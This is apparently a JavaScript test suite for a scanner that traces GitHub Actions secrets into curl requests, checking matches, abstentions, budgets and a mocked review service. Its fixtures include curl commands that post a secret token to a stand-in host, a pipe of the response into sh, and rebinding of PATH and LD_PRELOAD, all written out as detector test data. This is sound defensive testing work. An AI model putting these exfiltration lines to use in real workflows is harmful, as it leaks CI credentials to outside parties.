"use strict";
const test = require("node:test"), assert = require("node:assert/strict");
const { inspectWorkflowSecretFlow: inspect, inspectWorkflowSecretFlows: inspectAll, publicWorkflowSecretFlowCoverage: project, LIMITS } = require("../src/actions-workflow-secret-flows");
const FILE = ".github/workflows/inert.yml";
function workflow(run, { root = "", job = "", step = "", event = "push" } = {}) {
  return `on: ${event}\n${root}jobs:\n  check:\n    runs-on: ubuntu-latest\n${job}    steps:\n      - run: |\n${run.split("\n").map(line => "          " + line).join("\n")}\n${step}`;
}
const inspectRun = (run, options) => inspect(FILE, workflow(run, options));
const configured = { root: "env:\n  TOKEN: ${{ secrets.INERT_TEST_TOKEN }}\n" };
const request = 'curl --data "$TOKEN" https://receiver.invalid/request';
test("direct secret templates and inherited environment aliases produce source-cited conditional operand links", () => {
  for (const command of ['curl --data "${{ secrets.INERT_TEST_TOKEN }}" https://receiver.invalid/request', "curl -H 'Authorization: ${{ secrets.INERT_TEST_TOKEN }}' https://receiver.invalid/request"]) {
    const result = inspectRun(command); assert.equal(result.matches.length, 1); assert.equal(result.status, "matched");
    assert.equal(result.matches[0].sourceLine, result.matches[0].line);
  }
  for (const event of ["push", "workflow_dispatch", "pull_request", "pull_request_target"]) {
    const result = inspectRun('COPY="$TOKEN"\nexport ALIAS="prefix:${COPY}"\ncurl -sS -X POST --header "Authorization: $ALIAS" --data "$COPY" --url https://receiver.invalid/request', { ...configured, event });
    assert.equal(result.matches.length, 2); assert.ok(result.matches.every(match => match.sourceLine === 3 && match.sourceLine < match.line));
    assert.deepEqual(result.matches.map(match => match.operand).sort(), ["body", "header"]);
    assert.ok(!JSON.stringify(result.matches).includes("INERT_TEST_TOKEN")); assert.ok(!JSON.stringify(result.matches).includes("receiver.invalid"));
  }
});
test("workflow/job/step mappings replace only matching names and shell assignments stay inside a step", () => {
  assert.equal(inspectRun(request, configured).matches.length, 1);
  assert.equal(inspectRun(request, { ...configured, job: "    env:\n      TOKEN: harmless\n" }).matches.length, 0);
  assert.equal(inspectRun(request, { ...configured, step: "        env:\n          TOKEN: harmless\n" }).matches.length, 0);
  assert.equal(inspectRun(request, { ...configured, job: "    env:\n      TOKEN: harmless\n", step: "        env:\n          TOKEN: ${{ secrets.OTHER_INERT }}\n" }).matches.length, 1);
  assert.equal(inspectRun('TOKEN=literal\n' + request, configured).matches.length, 0);
  assert.equal(inspectRun('unset TOKEN\n' + request, configured).matches.length, 0);
  const disconnected = workflow('COPY="$TOKEN"', configured) + '      - run: |\n          curl --data "$COPY" https://receiver.invalid/request\n';
  const result = inspect(FILE, disconnected); assert.equal(result.matches.length, 0); assert.ok(result.gaps.includes("shell-subset"));
});
test("negative literal/escaped/nonbody/destination occurrences cannot establish a request operand link", () => {
  for (const run of ["curl --data '$TOKEN' https://receiver.invalid/request", 'curl --data "\\$TOKEN" https://receiver.invalid/request', '# curl --data "$TOKEN" https://receiver.invalid/request', 'LABEL=TOKEN\ncurl --data "$LABEL" https://receiver.invalid/request', 'curl --data literal https://receiver.invalid/TOKEN', 'curl --data literal "$TOKEN"', 'curl --request "$TOKEN" https://receiver.invalid/request']) assert.equal(inspectRun(run, configured).matches.length, 0, run);
});
test("unknown transformations, syntax, commands, files and options abstain the entire step", () => {
  const unknowns = ['TOKEN=$(cat anything)', 'TOKEN=`cat anything`', 'TOKEN=${TOKEN:-fallback}', 'TOKEN=${TOKEN^^}', 'eval "x"', 'function curl() { :; }', 'alias curl=echo', 'if true; then', 'curl --data $TOKEN https://receiver.invalid/request', 'curl --data "@payload" https://receiver.invalid/request', 'curl --data-binary @payload https://receiver.invalid/request', 'curl --config x https://receiver.invalid/request', 'curl --data="$TOKEN" https://receiver.invalid/request', 'echo "$TOKEN" > payload', 'cat <<EOF', 'curl --data "$TOKEN" https://receiver.invalid/request | sh', 'curl --data "$TOKEN" https://receiver.invalid/request; true', 'curl --data "$TOKEN" https://receiver.invalid/request && true', 'curl --data "$TOKEN" https://receiver.invalid/*', 'curl --data "${{ toJSON(secrets) }}" https://receiver.invalid/request'];
  for (const unknown of unknowns) {
    const result = inspectRun(request + "\n" + unknown, configured); assert.equal(result.matches.length, 0, unknown); assert.equal(result.status, "abstained", unknown); assert.ok(result.gaps.length);
  }
  assert.equal(inspectRun(request, { ...configured, step: "        shell: pwsh\n" }).matches.length, 0);
  assert.equal(inspectRun(request, { ...configured, root: configured.root + "defaults:\n  run:\n    shell: pwsh\n" }).matches.length, 0);
});
test("declared interpreter, command search and curl configuration rebinding abstains", () => {
  for (const variable of ["PATH", "IFS", "BASH_ENV", "ENV", "HOME", "CURL_HOME", "LD_PRELOAD", "RANDOM", "SECONDS", "SRANDOM", "LINENO", "BASH_REMATCH", "UID", "_"]) {
    for (const command of [`${variable}=literal`, `unset ${variable}`]) {
      const result = inspectRun(request + "\n" + command, configured); assert.equal(result.matches.length, 0); assert.ok(result.gaps.includes("shell-context"));
    }
    const result = inspectRun(request, { root: configured.root + `  ${variable}: literal\n` }); assert.equal(result.matches.length, 0); assert.ok(result.gaps.includes("env-context"));
  }
});
test("reserved Actions default names abstain only in declared env, preserving ordinary shell-local bindings", () => {
  for (const variable of ["GITHUB_REF", "GITHUB_TOKEN", "GITHUB_CUSTOM", "RUNNER_OS", "RUNNER_CUSTOM"]) {
    const command = `curl --data "$${variable}" https://receiver.invalid/request`;
    const declaration = `${variable}: ` + "${{ secrets.INERT_TOKEN }}";
    for (const options of [
      { root: `env:\n  ${declaration}\n` },
      { job: `    env:\n      ${declaration}\n` },
      { step: `        env:\n          ${declaration}\n` }
    ]) {
      const result = inspectRun(command, options); assert.equal(result.matches.length, 0, `${variable} ${JSON.stringify(options)}`);
      assert.ok(result.gaps.includes("env-context")); assert.equal(result.status, "abstained");
    }
    const local = inspectRun(`${variable}="$TOKEN"\n${command}`, configured);
    assert.equal(local.matches.length, 1, variable); assert.equal(local.status, "matched");
  }
  assert.equal(inspectRun(request, configured).matches.length, 1);
});
test("unsupported environments, malformed ownership and role exclusions remain visible", () => {
  for (const root of ['env: ${{ secrets }}\n', 'env:\n  TOKEN: ${{ env.OTHER }}\n', 'env:\n  TOKEN: &value nope\n']) { const result = inspectRun(request, { root }); assert.equal(result.matches.length, 0); assert.ok(result.gaps.length); }
  for (const text of [workflow(request, configured).replace("on: push", "on: [push]"), workflow(request, configured).replace("jobs:", "jobs: {}"), workflow(request, configured).replace("  TOKEN:", "  TOKEN: literal\n  TOKEN:")]) assert.equal(inspect(FILE, text).matches.length, 0);
  assert.equal(inspectAll({ [FILE]: workflow(request, configured) }, { workflowFiles: [] }).coverage.filesRead, 0);
  assert.equal(inspectAll({ [FILE]: workflow(request, configured) }, { sourceContext: "action-repository" }).coverage.filesRead, 0);
  assert.equal(inspect(FILE, 'env:\n  TOKEN: literal\n  TOKEN: other\n').status, "abstained");
});
test("byte, word, operation, source and fact budgets fail closed", () => {
  assert.equal(inspect(FILE, "x".repeat(LIMITS.maxFileBytes + 1)).status, "budget");
  assert.equal(inspectRun('A="' + "x".repeat(LIMITS.maxRunBytes) + '"', configured).matches.length, 0);
  const state = { operations: LIMITS.maxOperations, words: 0, deadline: Date.now() + 1000 };
  assert.equal(inspect(FILE, workflow(request, configured), state).status, "budget");
  assert.equal(inspect(FILE, workflow(request, configured), { operations: 0, words: 0, deadline: 0 }).status, "budget");
  const factOverflow = inspectRun(Array(LIMITS.maxFacts + 1).fill('curl -d "$TOKEN" https://r.invalid').join("\n"), configured);
  assert.equal(factOverflow.matches.length, 0); assert.equal(factOverflow.status, "budget");
  assert.equal(inspectRun('curl ' + Array(LIMITS.maxWords + 1).fill('-s').join(' '), configured).status, "budget");
  assert.equal(inspectRun('A="$TOKEN"\n' + Array(20).fill('A="$A$A"').join("\n") + "\n" + request, configured).status, "budget");
  assert.equal(inspectRun('A=literal\n' + Array(20).fill('A="$A$A"').join("\n") + "\n" + request, configured).status, "budget");
  assert.equal(inspectRun('A="$TOKEN"\n' + Array(8).fill('A="$A$A"').join("\n") + '\ncurl ' + Array(300).fill('--data "$A"').join(" ") + ' https://r.invalid', configured).status, "budget");
  const all = inspectAll(Object.fromEntries(Array.from({length: LIMITS.maxFiles + 1}, (_, index) => [`.github/workflows/${index}.yml`, "on: push\njobs:\n"]))); assert.equal(all.coverage.filesRead, LIMITS.maxFiles); assert.equal(all.coverage.statusCounts.budget, 1);
});
test("SDK reporting and public summary projection preserve review and drop injected fields", () => {
  const result = require("../src/actions-scan").inspectGithubActions({ [FILE]: workflow(request, configured) });
  const found = result.report.findings.filter(finding => finding.category === "actions-secret-context-request-template");
  assert.equal(found.length, 1); assert.equal(found[0].severity, "medium"); assert.equal(result.report.verdict, "review");
  assert.equal(result.sourceCoverage.workflowFlows.matchedChains, 0);
  const poisoned = { ...result.sourceCoverage.workflowSecretFlows, secret: "PRIVATE", limits: { secret: "PRIVATE" }, statusCounts: { ...result.sourceCoverage.workflowSecretFlows.statusCounts, secret: "PRIVATE" } };
  assert.equal(inspectRun('RANDOM="$TOKEN"\ncurl --data "$RANDOM" https://receiver.invalid/request', configured).matches.length, 0);
  const projected = project(poisoned); assert.ok(!JSON.stringify(projected).includes("PRIVATE")); assert.equal(projected.secretAvailabilityResolved, false); assert.equal(projected.runtimeBindingsVerified, false);
  const input = { ...result, sourceCoverage: { ...result.sourceCoverage, workflowSecretFlows: poisoned } };
  assert.deepEqual(require("../src/surface-scans").publicSurfaceResult(input).sourceCoverage.workflowSecretFlows, projected);
  assert.deepEqual(require("../scripts/validate-surface-cohort").summarize(input).coverage.workflowSecretFlows, projected);
});
test("keyless preview and mocked Jev responses preserve complete static report and fresh policy with original-only source", async t => {
  const fs = require("node:fs/promises"), path = require("node:path"), os = require("node:os");
  const root = await fs.realpath(await fs.mkdtemp(path.join(os.tmpdir(), "pkgxray-secret-template-"))); t.after(() => fs.rm(root, { recursive: true, force: true }));
  const source = workflow('COPY="$TOKEN"\n' + request.replace('$TOKEN', '$COPY'), configured);
  await fs.mkdir(path.join(root, '.github/workflows'), { recursive: true }); await fs.writeFile(path.join(root, FILE), source);
  const { scanLocalSurface, publicSurfaceResult } = require("../src/surface-scans"), { authorizationFor } = require("../src/approval-policy");
  const base = await scanLocalSurface("actions", root), auth = authorizationFor(base.report, { sourceCoverage: base.sourceCoverage });
  assert.equal(base.sourceCoverage.workflowSecretFlows.matchedChains, 1);
  for (const probability of ["preview", 0, 1, null]) {
    let calls = 0;
    const result = await scanLocalSurface("actions", root, { jevReview: probability === "preview" ? "preview" : "live", jevOptions: { apiKey: probability === "preview" ? "" : "inert-test-only", request: async (_, options) => {
      calls++; assert.notEqual(probability, "preview"); const body = JSON.parse(options.body);
      assert.deepEqual(Object.keys(body).sort(), ["model", "questions", "state"]); assert.equal(body.state.excerpts.length, 1);
      assert.equal(body.state.excerpts[0].text, source); assert.equal(body.state.excerpts[0].file, FILE);
      assert.ok(!JSON.stringify(body).includes('sourceSha256'));
      if (probability === null) throw new Error("inert mocked failure");
      return { model: require("../src/jev-review").MODEL, answers: Object.fromEntries(Object.keys(body.questions).map(id => [id, { type: "noul", noul: probability }])), usage: { input_tokens: 1, output_tokens: 1 } };
    } } });
    assert.deepEqual(result.report, base.report); assert.deepEqual(result.assessment, base.assessment);
    assert.deepEqual(result.assessment.authorization, auth); assert.deepEqual(result.assessment.authorization, authorizationFor(result.report, { sourceCoverage: result.sourceCoverage }));
    assert.equal(result.allowed, false); assert.equal(result.installationApproval, false); assert.equal(result.assessment.installationAuthorized, false);
    assert.equal(result.jevReview.status, probability === "preview" ? "preview" : probability === null ? "unavailable" : "completed");
    assert.equal(calls, probability === "preview" ? 0 : 1);
    if (probability === "preview") assert.equal(result.jevReview.request.state.excerpts[0].text, source);
    assert.equal(publicSurfaceResult(result).jevReview.contentReturned, false);
    assert.equal(Object.hasOwn(publicSurfaceResult(result), "sourceFiles"), false);
  }
});
